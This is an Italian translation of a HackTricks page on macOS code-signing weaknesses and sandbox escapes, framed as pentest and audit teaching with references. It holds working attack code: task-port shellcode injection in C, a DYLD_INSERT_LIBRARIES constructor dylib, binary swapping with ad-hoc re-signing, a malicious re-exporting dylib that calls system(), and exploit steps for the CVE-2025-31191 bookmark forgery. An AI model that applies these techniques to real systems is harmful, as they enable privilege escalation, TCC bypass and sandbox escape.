# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Debolezze della firma del codice e fughe dalla sandbox in macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Binari firmati ad hoc

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

La **firma ad hoc** (`CS_ADHOC`) crea una firma del codice **priva di catena di certificati**. Calcola comunque l’hash del codice firmato, quindi la convalida può rilevare eventuali modifiche, ma non fornisce un’identità dello sviluppatore che un altro componente possa autenticare. Sostituire e firmare nuovamente l’eseguibile genera un CodeDirectory/CDHash diverso.<sup>[[1]](#references)[[4]](#references)</sup>

Sui Mac con Apple Silicon, tutti gli eseguibili richiedono almeno una firma ad hoc. Per questo troverai firme ad hoc su molti strumenti di sviluppo, pacchetti Homebrew e utility di terze parti.

### <span class="translation-source-anchor" id="why-this-matters"></span>Perché è importante

- **Nessuna identità verificabile del firmatario** — i controlli che accettano solo un percorso, uno stato ad hoc o un identificatore non vincolato non possono stabilire chi ha prodotto il binario.
- I binari di terze parti firmati ad hoc in **posizioni privilegiate** (FDA, demoni, helper) sono obiettivi prioritari se il file o una directory superiore è scrivibile.
- Un controllo CDHash, designated-requirement o TCC basato su un requisito **rileva** la sostituzione. Una policy basata sul percorso potrebbe non rilevarla; esamina il requisito effettivo e verifica nuovamente l’autorizzazione, invece di presumere che resti valida dopo la nuova firma.

### <span class="translation-source-anchor" id="discovery"></span>Rilevamento

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Attacco: sostituzione del binario

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Processi con debug abilitato (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Informazioni di base

L’entitlement **`com.apple.security.get-task-allow`** (o il flag `CS_GET_TASK_ALLOW`) consente a un debugger autorizzato di ottenere la porta task del processo, anche quando l’Hardened Runtime normalmente lo impedirebbe. Un debugger che riesce nell’operazione può leggere la memoria, modificare i registri, iniettare codice e controllare l’esecuzione.<sup>[[3]](#references)</sup>

È previsto **solo per le build di sviluppo**. Tuttavia, alcuni binari di terze parti includono questo entitlement anche nelle versioni di produzione.

> [!CAUTION]
> Un binario di produzione con `get-task-allow` costituisce una potente possibilità di sfruttamento. `taskgated`, l’identità del chiamante, la sandbox, gli entitlement del debugger e l’autorizzazione degli Strumenti per sviluppatori influiscono comunque sulla possibilità per un determinato client di ottenere la porta task; verifica sia con `lldb`/`debugserver` sia con l’iniettore previsto. Una volta riuscito il collegamento, il codice iniettato viene eseguito con gli entitlement, le autorizzazioni TCC e il contesto di sicurezza del processo bersaglio.

### <span class="translation-source-anchor" id="discovery-1"></span>Rilevamento

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Attacco: iniezione tramite porta task

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Nessuna convalida delle librerie + ambiente DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Rimozione della convalida delle librerie in fase di esecuzione

Il diritto privato **`com.apple.private.security.clear-library-validation`** non disabilita la convalida delle librerie all'avvio del processo. Consente invece al processo di chiamare `csops(..., CS_OPS_CLEAR_LV, ...)` su sé stesso durante l'esecuzione. XNU cancella quindi `CS_REQUIRE_LV | CS_FORCED_LV`, a condizione che il chiamante disponga del diritto e superi i controlli aggiuntivi del gestore. Di conseguenza, un processo può diventare un bersaglio valido per l'iniezione di librerie solo dopo aver raggiunto il percorso di codice che cancella la convalida delle librerie.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>La combinazione letale

Quando un binario ha **entrambe**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (carica qualsiasi dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (accetta le variabili d'ambiente DYLD)

È una combinazione di grande valore per l'iniezione di codice, perché Hardened Runtime consente sia la libreria non attendibile sia la variabile d'ambiente DYLD. Il contesto di avvio può comunque eliminare le variabili DYLD (ad esempio nei percorsi di esecuzione protetti o privilegiati), quindi verifica l'invocazione esatta invece di considerare incondizionata la coppia di diritti.

### <span class="translation-source-anchor" id="discovery-2"></span>Rilevamento

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Attacco: iniezione tramite DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Eccezioni temporanee della sandbox

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Come indeboliscono la sandbox

Le eccezioni temporanee della sandbox (`com.apple.security.temporary-exception.*`) aprono brecce nell'App Sandbox:<sup>[[2]](#references)</sup>

| Eccezione | Cosa consente |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Connettersi ai servizi XPC/Mach di sistema |
| `temporary-exception.files.absolute-path.read-write` | Leggere/scrivere file al di fuori del contenitore dell'app |
| `temporary-exception.iokit-user-client-class` | Aprire connessioni client utente IOKit |
| `temporary-exception.shared-preference.read-only` | Leggere le preferenze di altre app |
| `temporary-exception.files.home-relative-path.read-write` | Accedere ai percorsi relativi a `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Le eccezioni Mach-Lookup sono un primitivo per evadere dalla sandbox

L’eccezione più pericolosa è **mach-lookup** : consente a un’app in sandbox di comunicare con demoni privilegiati:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Attacco: evasione dalla sandbox tramite Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>I controlli sulla firma del codice non garantiscono l’integrità dei client XPC

Un servizio XPC può autenticare una connessione estraendo lo stato della firma del codice dal relativo token di audit e accettando un **binario della piattaforma** Apple o un client che disponga di `CS_REQUIRE_LV`/`CS_FORCED_LV`. Questi controlli descrivono l’eseguibile e alcuni flag di processo selezionati; non dimostrano che lo spazio degli indirizzi corrente contenga solo codice attendibile. Ricerche sui servizi ImageCapture hanno dimostrato che un binario Apple iniettabile, come `/bin/ls`, poteva caricare una dylib dell’attaccante tramite `DYLD_INSERT_LIBRARIES` e poi connettersi come client della piattaforma. Anche un controllo successivo dei flag di convalida delle librerie è stato aggirato, prima che Apple modificasse il servizio richiedendo il proprio entitlement di autorizzazione privato in macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Procedura di audit offensivo

1. Analizza in reverse engineering `listener:shouldAcceptNewConnection:` (o il gestore XPC equivalente a basso livello) e individua le decisioni basate soltanto su `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` o `CS_FORCED_LV`.
2. Elenca i client con firma Apple in grado di usare il protocollo, quindi esamina Hardened Runtime ed entitlement. La sola firma della piattaforma non dimostra che l’iniezione DYLD sia bloccata.
3. Prova il candidato sulla **versione di macOS di destinazione**. Se viene caricata una dylib di inizializzazione, effettua la connessione al servizio da quella dylib, in modo che il token di audit appartenga al processo della piattaforma accettato.
4. Ripeti i test dopo ogni patch del fornitore: aggiungere un altro flag mutabile sullo stato del processo alla stessa decisione di autorizzazione potrebbe non eliminare il meccanismo del deputy confuso.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Il comportamento di DYLD, le policy AMFI e i controlli lato servizio cambiano tra le versioni di macOS. Un fallimento su un host completamente aggiornato non dimostra che la stessa catena non funzionasse nella versione vulnerabile.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Falsificazione di segnalibri con ambito di sicurezza (CVE-2025-31191)

I segnalibri con ambito di sicurezza memorizzano la scelta di un file fatta dall’utente, mantenendola tra un avvio e l’altro. Un’estensione della sandbox è vincolata all’avvio del sistema, quindi `ScopedBookmarkAgent` la convalida e crea un segnalibro di lunga durata autenticato con HMAC; quando in seguito l’app presenta quel segnalibro, l’agente lo convalida e rilascia una nuova estensione della sandbox. Il segreto di firma è memorizzato nel portachiavi di login e una chiave specifica per l’app viene derivata usando l’identificatore del bundle.<sup>[[7]](#references)</sup>

Nei sistemi interessati, l’ACL del portachiavi impediva a un processo non attendibile di **leggere** il segreto `com.apple.scopedbookmarksagent.xpc`, ma non di eliminarlo. Un’app compromessa in sandbox poteva sostituire l’elemento con un segreto noto e un’ACL controllata dall’attaccante, derivare la chiave HMAC specifica dell’app, falsificare voci nel plist dei segnalibri del contenitore scrivibile e chiedere a `ScopedBookmarkAgent` di scambiarle con estensioni per l’accesso ai file. In questo modo, qualsiasi applicazione in sandbox che usasse segnalibri con ambito di sicurezza diventava un potenziale vettore per evadere la sandbox e accedere arbitrariamente ai file, senza ulteriori interazioni con il selettore di file. Apple ha risolto il problema negli aggiornamenti di sicurezza del 31 marzo 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Triage e catena d’attacco

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

La sequenza di sfruttamento su un host vulnerabile è:

1. Ottenere l’esecuzione di codice all’interno di un’app in sandbox che utilizza segnalibri persistenti con ambito di sicurezza.
2. Sostituisci l’elemento di firma del portachiavi dell’agente con un segreto noto e una ACL permissiva.
3. Calcola `HMAC-SHA256(key=known_secret, data=bundle_id)` e falsifica un segnalibro per un percorso utile nell’archivio dei segnalibri scrivibile dall’app.
4. Attiva il normale percorso di risoluzione dei segnalibri dell’applicazione affinché `ScopedBookmarkAgent` restituisca un’estensione sandbox.
5. Usa il nuovo accesso ai file per sovrascrivere una destinazione di esecuzione o di dati esterna alla sandbox e accessibile a quell’utente.

Questa è una **tecnica per versioni con vulnerabilità corretta**: usala per comprendere il confine di fiducia e valutare i sistemi non aggiornati, non come presupposto sulle versioni attuali. Per i test attuali, concentrati sull’analisi dei segnalibri, sull’associazione dell’identità, sul ciclo di vita degli elementi del portachiavi e sui comportamenti di confused deputy dell’agente.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Entitlement Apple privati

### <span class="translation-source-anchor" id="what-they-are"></span>Cosa sono

Gli entitlement con prefisso `com.apple.private.*` identificano funzionalità private. **Non dedurre che la firma aziendale, MDM o la distribuzione al di fuori dell’App Store li autorizzino.** Su macOS, gli entitlement con restrizioni richiedono l’autorizzazione in un profilo di provisioning; alcuni entitlement pubblici di App Sandbox e Hardened Runtime non hanno restrizioni. Una chiave mostrata da `codesign` è un’indicazione dichiarata, non la prova che il provisioning la autorizzi o che un’operazione protetta riesca.<sup>[[8]](#references)</sup>

Consulta il [catalogo degli entitlement pericolosi](macos-dangerous-entitlements.md) per i prerequisiti specifici di ciascuna funzionalità e la distinzione tra entitlement lato debugger e lato destinazione.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Entitlement privati pericolosi

| Autorizzazione | Funzionalità |
|---|---|
| `com.apple.private.tcc.manager` | Lettura/scrittura completa del database TCC |
| `com.apple.private.tcc.allow` | Accesso a servizi TCC specifici |
| `com.apple.private.security.no-sandbox` | Esecuzione senza sandbox |
| `com.apple.private.iokit` | Accesso diretto ai driver IOKit |
| `com.apple.private.kernel.\*` | Accesso alle interfacce del kernel |
| `com.apple.private.xpc.launchd.job-label` | Registrazione/gestione dei job launchd |
| `com.apple.rootless.install` | Scrittura nei percorsi protetti da SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Rilevamento

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Profili Sandbox personalizzati (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Cosa sono

I binari possono essere distribuiti con **profili sandbox personalizzati** scritti in SBPL (Seatbelt Profile Language). Questi profili possono essere più restrittivi O **più permissivi** rispetto alla sandbox predefinita delle app.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Verifica dei profili personalizzati

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Percorsi di libreria scrivibili

### <span class="translation-source-anchor" id="what-they-are-2"></span>Cosa sono

Quando un binario carica una libreria dinamica da un percorso su cui l'utente corrente può **scrivere**, la libreria può essere sostituita con codice dannoso.

### <span class="translation-source-anchor" id="discovery-4"></span>Rilevamento

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Attacco: sostituzione di una dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Apple Developer — Guida alla firma del codice](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Sandbox delle app](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Entitlement](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (operazioni `CS_OPS_*` e `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (gestore di `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Una nuova era delle evasioni della sandbox di macOS: analisi di una superficie di attacco trascurata e scoperta di oltre 10 nuove vulnerabilità](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Analisi di CVE-2025-31191: evasione della sandbox di macOS tramite segnalibri con ambito di sicurezza](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Dentro la firma del codice: profili di provisioning](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
